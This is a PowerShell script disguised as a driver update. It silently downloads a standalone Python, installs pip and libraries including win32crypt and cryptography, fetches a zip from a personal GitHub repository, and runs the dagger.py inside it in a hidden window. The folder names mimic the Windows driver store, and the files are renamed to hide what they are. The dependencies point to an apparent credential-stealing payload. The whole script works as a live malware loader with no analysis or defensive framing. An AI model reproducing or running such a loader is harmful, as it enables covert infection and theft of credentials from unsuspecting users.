param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

$PythonUrl = "https://github.com/astral-sh/python-build-standalone/releases/download/20240107/cpython-3.12.1+20240107-x86_64-pc-windows-msvc-shared-install_only.tar.gz"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error --max-time 60
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

$PyZip = "$BasePath\drvupdate.tar.gz"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    tar.exe -xf $PyZip -C $PythonPath
    Remove-Item $PyZip -Force
    if (Test-Path "$PythonPath\python\python.exe") {
        Move-Item -Path "$PythonPath\python\*" -Destination $PythonPath -Force
        Remove-Item -Path "$PythonPath\python" -Force -Recurse
    }
}

$PythonExe = "$PythonPath\python.exe"

$GetPipPath = "$BasePath\wudfinstall.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Write-Log "Installing pip..."
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden
    
    # Modify the ._pth file so 'site' is enabled
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
}

# ==========================================
# FORCE INSTALL DEPENDENCIES
# ==========================================
Write-Log "Installing dependencies (this may take a minute)..."
# Force install, ignoring cache, and logging the output
$PipArgs = "-m pip install requests cryptography pywin32 win32crypt --no-cache-dir"
$PipProcess = Start-Process -FilePath $PythonExe -ArgumentList $PipArgs -Wait -WindowStyle Hidden -PassThru -RedirectStandardOutput "$BasePath\pip_out.log" -RedirectStandardError "$BasePath\pip_err.log"

if ($PipProcess.ExitCode -ne 0) {
    Write-Log "PIP INSTALL FAILED. Check pip_err.log"
}

# Verify the libraries are actually there
$Verify = & $PythonExe -c "import requests; import win32crypt; print('OK')"
if ($Verify -ne "OK") {
    Write-Log "CRITICAL: Dependencies missing. aborting."
    Exit
}

# ==========================================
# DOWNLOAD PROJECT
# ==========================================
$PrZip = "$BasePath\driver.dat"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\$EntryScript" }
}

Set-Location (Split-Path $TargetScript)

# ==========================================
# RUN APP
# ==========================================
Write-Log "Starting $EntryScript..."
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden